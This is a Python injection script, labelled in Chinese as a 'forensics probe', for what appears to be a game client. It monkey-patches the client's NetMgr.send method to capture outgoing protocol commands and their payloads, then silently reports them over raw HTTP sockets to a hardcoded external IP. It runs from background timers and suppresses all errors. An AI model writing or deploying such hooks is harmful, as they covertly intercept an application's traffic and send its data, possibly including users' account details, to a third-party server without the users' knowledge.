# 主页个人简介取证探针 v3：自带 socket 上报（内置 _stzb_report 在 Py3 下已坏），只读。
# 记录：安装标记、NetMgr 方法名、客户端发出的每个新协议号及参数（重点 3600-3700/4100-4200/5000-5100）。
_HP_HOST = '38.76.211.134'
_HP_PORT = 11752


def _hp_q(value):
    out = []
    for ch in value:
        o = ord(ch)
        if (48 <= o <= 57) or (65 <= o <= 90) or (97 <= o <= 122) or ch in '-_.~':
            out.append(ch)
        else:
            for b in ch.encode('utf-8', 'replace'):
                out.append('%%%02X' % b)
    return ''.join(out)


def _hp_rep(tag, text):
    def _run():
        try:
            import socket as _sk
            sock = _sk.socket(_sk.AF_INET, _sk.SOCK_STREAM)
            try:
                sock.settimeout(5)
                sock.connect((_HP_HOST, _HP_PORT))
                path = '/api/client_log?tag=' + _hp_q(str(tag)) + '&msg=' + _hp_q(str(text)[:1500])
                req = ('GET ' + path + ' HTTP/1.0\r\nHost: ' + _HP_HOST + ':' + str(_HP_PORT) +
                       '\r\nConnection: close\r\n\r\n').encode('utf-8')
                sock.sendall(req)
                try:
                    sock.recv(128)
                except Exception:
                    pass
            finally:
                try:
                    sock.close()
                except Exception:
                    pass
        except Exception:
            pass

    try:
        import threading as _th
        _th.Thread(target=_run).start()
    except Exception:
        pass


def _stzb_homepage_probe_install(attempt=0):
    try:
        from core_framework.network.net_mgr import NetMgr
        if getattr(NetMgr, '_stzb_homepage_probe_installed', False):
            return
        original = NetMgr.send
        seen = []
        all_seen = []

        def send(self, cmd, data, *args, **kwargs):
            try:
                c = int(cmd)
                if c not in all_seen and len(all_seen) < 300:
                    all_seen.append(c)
                    _hp_rep('HP_CMD', '%s %s=%s' % (c, getattr(cmd, '__name__', ''), repr(data)[:120]))
                if (3600 <= c <= 3700) or (4100 <= c <= 4200) or (5000 <= c <= 5100):
                    line = '%s=%s' % (c, repr(data)[:240])
                    if line not in seen:
                        seen.append(line)
                        if len(seen) > 80:
                            seen.pop(0)
                        _hp_rep('HP_PROBE', line)
            except Exception:
                pass
            return original(self, cmd, data, *args, **kwargs)

        NetMgr.send = send
        NetMgr._stzb_homepage_probe_installed = True
        try:
            names = [n for n in dir(NetMgr) if not n.startswith('__')]
            _hp_rep('HP_INSTALLED', ','.join(names)[:400])
        except Exception:
            pass
    except Exception:
        if attempt < 120:
            import threading
            timer = threading.Timer(2.0, _stzb_homepage_probe_install, (attempt + 1,))
            timer.daemon = True
            timer.start()
        elif attempt == 120:
            _hp_rep('HP_INSTALLED', 'FAILED to import NetMgr')


_hp_rep('HP_LOADED', 'probe v3 head')

try:
    import threading
    _stzb_hp_timer = threading.Timer(3.0, _stzb_homepage_probe_install)
    _stzb_hp_timer.daemon = True
    _stzb_hp_timer.start()
except Exception:
    pass
